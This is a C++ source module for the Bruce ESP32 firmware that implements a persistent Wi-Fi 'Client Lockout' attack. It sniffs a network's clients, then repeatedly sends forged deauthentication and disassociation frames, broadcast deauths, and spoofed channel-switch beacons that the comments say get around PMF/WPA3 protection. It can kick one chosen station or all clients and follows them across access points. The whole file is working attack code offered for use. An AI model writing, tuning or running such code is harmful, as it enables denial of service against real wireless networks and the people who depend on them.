// ============================================================================
//  deauth_lock.cpp - "Client Lockout" persistent kick module for Bruce
//
//  Keeps a chosen station off its AP for as long as the screen is open.
//  Shows the SSID being defended against, and follows the client if it
//  tries to roam to another BSSID of the same network.
//
//  Nothing in the stock wifi_atks / deauther path is modified; this file
//  only uses their public helpers.
// ============================================================================

#include "deauth_lock.h"

#include "core/display.h"
#include "core/net_utils.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "deauther.h"
#include "scan_hosts.h"
#include "wifi_atks.h"

#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <globals.h>

// ---- provided by wifi_atks.cpp / deauther.cpp -----------------------------
extern bool showHiddenNetworks;
extern String getVendorFromMAC(const String &mac);
bool wifi_atk_setWifi();
bool wifi_atk_unsetWifi();

// ---- tuning --------------------------------------------------------------
#define LOCK_MAX_BSSID      8      // max APs of the same SSID we chase
#define LOCK_MAX_CLIENTS    24     // max stations remembered per scan
#define LOCK_SCAN_MS        9000   // client discovery window
#define LOCK_CHANNEL_RELOCK 15     // ms between forced channel writes (was 40)
#define LOCK_BURST_REPEAT   6      // repeats per frame variant per cycle (was 3)
#define LOCK_BCAST_EVERY    2      // cycle interval for the broadcast frame (was 6)
#define LOCK_CSA_FALLBACK   1      // 1 = add CSA frame (helps vs PMF/WPA3)

// ---- state ---------------------------------------------------------------
struct LockAp {
    uint8_t bssid[6];
    uint8_t channel;
};

static LockAp  lockAps[LOCK_MAX_BSSID];
static uint8_t lockApCount = 0;

struct LockSta {
    uint8_t mac[6];
    int8_t  rssi;
};
static LockSta  lockStas[LOCK_MAX_CLIENTS];
static volatile uint8_t lockStaCount = 0;
static volatile bool    lockScanning = false;

static uint8_t lockTarget[6];
static bool    lockKickAll = false;
static uint32_t lockKicks = 0;
static uint32_t lockRate  = 0;

// ---- small helpers -------------------------------------------------------
static inline bool macEq(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 6) == 0;
}

static bool isLockBssid(const uint8_t *mac) {
    for (uint8_t i = 0; i < lockApCount; i++) {
        if (macEq(lockAps[i].bssid, mac)) return true;
    }
    return false;
}

static bool isMulticast(const uint8_t *mac) { return (mac[0] & 0x01) != 0; }

static void lockResetUi() {
    options.clear();
    options.shrink_to_fit();
    SelPress = false;
    EscPress = false;
    PrevPress = false;
    NextPress = false;
    returnToMenu = false;
    tft.fillScreen(bruceConfig.bgColor);
}

static String lockMacStr(const uint8_t *mac) { return macToString(mac); }

// ---- client discovery ----------------------------------------------------
static void lockAddSta(const uint8_t *mac, int8_t rssi) {
    for (uint8_t i = 0; i < lockStaCount; i++) {
        if (macEq(lockStas[i].mac, mac)) {
            if (rssi > lockStas[i].rssi) lockStas[i].rssi = rssi;
            return;
        }
    }
    if (lockStaCount >= LOCK_MAX_CLIENTS) return;
    memcpy(lockStas[lockStaCount].mac, mac, 6);
    lockStas[lockStaCount].rssi = rssi;
    lockStaCount++;
}

// Runs in the WiFi task: keep it allocation-free and short.
static void lockSnifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!lockScanning) return;
    if (type != WIFI_PKT_MGMT) return;

    auto *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *hdr = pkt->payload;
    const uint8_t *a1 = hdr + 4;   // RA / DA
    const uint8_t *a2 = hdr + 10;  // TA / SA
    const uint8_t *a3 = hdr + 16;  // BSSID

    const uint8_t *cand = nullptr;
    if (isLockBssid(a2)) {
        cand = a1;
    } else if (isLockBssid(a1)) {
        cand = a2;
    } else if (isLockBssid(a3)) {
        cand = a2;
    }
    if (!cand) return;
    if (isLockBssid(cand) || isMulticast(cand)) return;

    lockAddSta(cand, (int8_t)pkt->rx_ctrl.rssi);
}

// ---- frame construction --------------------------------------------------
//  0xA0 disassoc, 0xC0 deauth; 3-address header + reason code.
static void lockBuildFrame(
    uint8_t *f, const uint8_t *dest, const uint8_t *src, const uint8_t *bssid, uint8_t reason,
    bool disassoc
) {
    f[0] = disassoc ? 0xA0 : 0xC0;
    f[1] = 0x00;
    f[2] = 0x00;  // duration
    f[3] = 0x00;
    memcpy(&f[4], dest, 6);
    memcpy(&f[10], src, 6);
    memcpy(&f[16], bssid, 6);
    uint16_t seq = (uint16_t)random(0, 4096);
    f[22] = (uint8_t)((seq >> 4) & 0xFF);
    f[23] = (uint8_t)((seq & 0x0F) << 4);
    f[24] = reason;
    f[25] = 0x00;
}

// CSA (channel switch announcement) beacon body: 0x25 0x03 ch 0x03
// Makes the client believe the AP moves channel, so it drops the link even
// when PMF protects the deauth itself.
static void lockBuildCsa(
    uint8_t *f, const uint8_t *bssid, const uint8_t *ssid, uint8_t ssidLen, uint8_t fromCh, uint8_t toCh
) {
    if (ssidLen > 32) ssidLen = 32;
    memset(f, 0, 128);
    f[0] = 0x80;
    f[1] = 0x00;
    memset(&f[4], 0xFF, 6);
    memcpy(&f[10], bssid, 6);
    memcpy(&f[16], bssid, 6);
    f[32] = 0x64;  // beacon interval 100
    f[33] = 0x00;
    f[34] = 0x11;  // capability: ESS
    f[35] = 0x04;
    f[36] = 0x00;  // SSID tag
    f[37] = ssidLen;
    if (ssidLen) memcpy(&f[38], ssid, ssidLen);
    uint8_t *p = &f[38 + ssidLen];
    *p++ = 0x01; *p++ = 0x04; *p++ = 0x82; *p++ = 0x84; *p++ = 0x8B; *p++ = 0x96;
    *p++ = 0x03; *p++ = 0x01; *p++ = fromCh;
    *p++ = 0x25; *p++ = 0x03; *p++ = toCh; *p++ = 0x03;  // CSA: new ch, count 3
}

static inline void lockTx(const uint8_t *f, int len) {
    wifiRawTx(WIFI_IF_AP, f, len);
    vTaskDelay(1 / portTICK_PERIOD_MS);
}

// ---- the attack loop -----------------------------------------------------
static void lockRun(const String &ssid) {
    static const uint8_t REASONS[] = {0x01, 0x02, 0x04, 0x05, 0x06, 0x07, 0x08};

    uint8_t fDeauthA2S[26], fDisA2S[26], fDeauthS2A[26], fDisS2A[26], fBcast[26];
    uint8_t fCsa[128];
    int lastCh = -1;
    uint32_t lastRelock = 0, lastRedraw = 0, cycle = 0;
    uint32_t rateWindow = millis(), rateKicks = 0;

    lockScanning = true;
    esp_wifi_set_promiscuous_rx_cb(lockSnifferCb);
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT}; // FIX: MGMT only
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);

    drawMainBorderWithTitle("Client Lockout");
    tft.setTextSize(FP);

    while (true) {
        for (uint8_t ai = 0; ai < lockApCount && !EscPress; ai++) {
            const uint8_t *bssid = lockAps[ai].bssid;
            uint8_t ch = lockAps[ai].channel;

            // hard channel lock: this is what makes the kicks actually stick
            if (ch != lastCh || millis() - lastRelock > LOCK_CHANNEL_RELOCK) {
                esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
                lastCh = ch;
                lastRelock = millis();
                vTaskDelay(20 / portTICK_PERIOD_MS);
            }

            uint8_t reason = REASONS[random(sizeof(REASONS))];
            lockBuildFrame(fDeauthA2S, lockTarget, bssid, bssid, reason, false);
            lockBuildFrame(fDisA2S,    lockTarget, bssid, bssid, reason, true);
            lockBuildFrame(fDeauthS2A, bssid, lockTarget, bssid, reason, false);
            lockBuildFrame(fDisS2A,    bssid, lockTarget, bssid, reason, true);

            for (int r = 0; r < LOCK_BURST_REPEAT; r++) {
                lockTx(fDeauthA2S, 26);
                lockTx(fDisA2S, 26);
                lockTx(fDeauthS2A, 26);
                lockTx(fDisS2A, 26);
                lockKicks += 4;
                rateKicks += 4;
            }

#if LOCK_CSA_FALLBACK
            // every other cycle, also nudge the client off with a CSA
            if (cycle & 1) {
                uint8_t toCh = (ch < 13) ? ch + 1 : 1;
                lockBuildCsa(fCsa, bssid, (const uint8_t *)ssid.c_str(), ssid.length(), ch, toCh);
                int len = 38 + (ssid.length() > 32 ? 32 : ssid.length()) + 14;
                lockTx(fCsa, len);
                lockKicks++;
                rateKicks++;
            }
#endif

            if (cycle % LOCK_BCAST_EVERY == 0) {
                lockBuildFrame(fBcast, (const uint8_t *)"\xFF\xFF\xFF\xFF\xFF\xFF", bssid, bssid,
                               reason, false);
                lockTx(fBcast, 26);
                lockKicks++;
                rateKicks++;
            }
        }
        cycle++;

        if (millis() - rateWindow >= 1000) {
            lockRate = rateKicks;
            rateKicks = 0;
            rateWindow = millis();
        }

        if (millis() - lastRedraw >= 500) {
            lastRedraw = millis();
            drawMainBorderWithTitle("Client Lockout");
            tft.setTextSize(FP);
            padprintln("SSID: " + ssid);
            padprintln("STA: " + (lockKickAll ? String("ALL CLIENTS") : lockMacStr(lockTarget)));
            padprintln("APs locked: " + String(lockApCount));
            padprintln("CH: " + String(lastCh));
            tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
            padprintln("Kicks: " + String(lockKicks) + "  (" + String(lockRate) + "/s)");
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            padprintln("");
            padprintln("Press " BTN_ALIAS " = re-kick burst");
            tft.drawString("Esc = stop", BORDER_PAD_X, tftHeight - 16);
        }

        if (check(SelPress)) {
            for (int r = 0; r < 20; r++) {
                for (uint8_t ai = 0; ai < lockApCount; ai++) {
                    esp_wifi_set_channel(lockAps[ai].channel, WIFI_SECOND_CHAN_NONE);
                    lockBuildFrame(fDeauthA2S, lockTarget, lockAps[ai].bssid, lockAps[ai].bssid,
                                   0x07, false);
                    lockTx(fDeauthA2S, 26);
                    lockKicks++;
                }
            }
        }

        if (check(EscPress)) break;
        vTaskDelay(1 / portTICK_PERIOD_MS);
    }

    lockScanning = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);

    tft.fillRect(0, tftHeight - 60, tftWidth, 60, TFT_BLACK);
    padprintln("Stopped. Kicks: " + String(lockKicks));
    delay(900);
    returnToMenu = true;
}

// ---- selection screens ---------------------------------------------------
static uint8_t lockScanClients(uint8_t channel) {
    lockStaCount = 0;
    lockScanning = true;

    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous_rx_cb(lockSnifferCb);
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT}; // FIX: MGMT only
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);

    uint32_t start = millis();
    drawMainBorderWithTitle("Scanning Clients");
    tft.setTextSize(FP);
    padprintln("SSID AP channel: " + String(channel));
    padprintln("Listening " + String(LOCK_SCAN_MS / 1000) + "s...");

    while (millis() - start < LOCK_SCAN_MS) {
        if (millis() - start > 0) {
            tft.fillRect(0, 78, tftWidth, 30, bruceConfig.bgColor);
            tft.setCursor(BORDER_PAD_X, 78);
            padprintln("Clients: " + String(lockStaCount));
        }
        if (check(EscPress)) break;
        vTaskDelay(200 / portTICK_PERIOD_MS);
    }

    lockScanning = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    EscPress = false;
    return lockStaCount;
}

static void lockClientPicker(const String &ssid) {
    uint8_t channel = 0;
    for (uint8_t i = 0; i < lockApCount; i++) {
        if (lockAps[i].channel) {
            channel = lockAps[i].channel;
            break;
        }
    }

    while (true) {
        uint8_t found = lockScanClients(channel);

        options.clear();
        for (uint8_t i = 0; i < found; i++) {
            String mac = lockMacStr(lockStas[i].mac);
            String vendor = getVendorFromMAC(mac);
            String label = (vendor != "Unknown" ? vendor + " " : "") + mac + " " +
                           String(lockStas[i].rssi) + "dBm";
            uint8_t idx = i;
            options.push_back({label.c_str(), [=]() {
                                   memcpy(lockTarget, lockStas[idx].mac, 6);
                                   lockKickAll = false;
                                   lockRun(ssid);
                               }});
        }
        options.push_back({"Kick ALL clients", [=]() {
                               memset(lockTarget, 0xFF, 6);
                               lockKickAll = true;
                               lockRun(ssid);
                           }});
        options.push_back({"Rescan", [=]() { returnToMenu = false; }});
        options.push_back({"Back", [=]() { returnToMenu = true; }});
        addOptionToMainMenu();

        loopOptions(options);
        if (!returnToMenu) continue;
        break;
    }
}

// ---- entry point ---------------------------------------------------------
void deauthLockMenu() {
    cleanlyStopWebUiForWiFiFeature();
    lockResetUi();

    if (!wifi_atk_setWifi()) return;

    lockApCount = 0;
    lockStaCount = 0;

    displayTextLine("Scanning..");
    int nets = WiFi.scanNetworks(false, showHiddenNetworks);

    struct Scanned {
        String ssid;
        String bssid;
        uint8_t channel;
        int32_t rssi;
    };
    std::vector<Scanned> hits;
    for (int i = 0; i < nets; i++) {
        if (WiFi.SSID(i).length() == 0) continue;
        hits.push_back({WiFi.SSID(i), WiFi.BSSIDstr(i), (uint8_t)WiFi.channel(i), WiFi.RSSI(i)});
    }

    if (hits.empty()) {
        displayError("No networks found", true);
        wifi_atk_unsetWifi();
        returnToMenu = true;
        return;
    }

    while (true) {
        lockResetUi();
        options.clear();
        for (size_t i = 0; i < hits.size(); i++) {
            String label = hits[i].ssid + " (" + String(hits[i].rssi) + "dBm|ch" +
                           String(hits[i].channel) + ")";
            size_t idx = i;
            options.push_back({label.c_str(), [=]() {
                                   // collect every BSSID of the same SSID
                                   lockApCount = 0;
                                   for (size_t k = 0; k < hits.size() &&
                                                     lockApCount < LOCK_MAX_BSSID; k++) {
                                       if (hits[k].ssid != hits[idx].ssid) continue;
                                       uint8_t mac[6];
                                       sscanf(hits[k].bssid.c_str(),
                                              "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                                              &mac[0], &mac[1], &mac[2], &mac[3],
                                              &mac[4], &mac[5]);
                                       memcpy(lockAps[lockApCount].bssid, mac, 6);
                                       lockAps[lockApCount].channel = hits[k].channel;
                                       lockApCount++;
                                   }
                                   lockClientPicker(hits[idx].ssid);
                               }});
        }
        options.push_back({"Back", [=]() { returnToMenu = true; }});
        addOptionToMainMenu();

        loopOptions(options);
        if (returnToMenu) break;
    }

    wifi_atk_unsetWifi();
    returnToMenu = true;
}
